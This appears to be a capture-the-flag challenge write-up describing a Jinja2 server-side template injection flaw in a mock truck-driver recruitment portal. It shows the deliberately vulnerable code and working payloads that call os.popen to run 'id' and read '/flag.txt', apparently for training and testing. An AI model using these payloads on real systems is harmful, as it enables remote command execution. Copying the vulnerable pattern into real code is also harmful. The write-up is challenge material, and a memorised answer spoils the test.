# ACAP-034 — Swift Shipping Recruitment Portal

**Difficulty:** 2 — Practitioner
**Type:** offensive

## Scenario

Swift Shipping & Transport Inc. is a logistics company that operates a public-facing website to recruit truck drivers. Prospective drivers can submit an application form with their personal details. After submission, the site displays a personalised thank-you message that includes the applicant's name.

## Vulnerability

The `/submit` route retrieves the `name` field from the POST body and embeds it directly into a format string before passing that string to Jinja2's `Template()` constructor for rendering:

```python
name = request.form['name']
thank_you_message = f'Thank you {name} for your submission.'
template = Template(thank_you_message)
rendered_template = template.render()
```

Because the attacker-controlled value is interpolated into the template *source* (not passed as a context variable), Jinja2 expressions inside `name` are evaluated at render time. The application uses the low-level `jinja2.Template` class directly rather than `render_template_string` with auto-escaping, making any Jinja2 expression — including ones that traverse the Python object hierarchy — executable.

## Attack Path

1. Navigate to `GET /application` and locate the driver application form.
2. Submit the form to `POST /submit` with the `name` parameter set to a Jinja2 SSTI payload. For example, to read the server's `/etc/passwd` or execute arbitrary commands:
   ```
   POST /submit
   Content-Type: application/x-www-form-urlencoded

   name={{config.__class__.__init__.__globals__['os'].popen('id').read()}}
   ```
3. The rendered thank-you page returns the output of the injected expression embedded in the response body.
4. To retrieve any flag file, use a payload such as:
   ```
   name={{config.__class__.__init__.__globals__['os'].popen('cat /flag.txt').read()}}
   ```

## Flag Location

The flag is returned inline in the HTML response body of `POST /submit`, rendered within the `{{ rendered_template }}` block of `thank_you.html`.
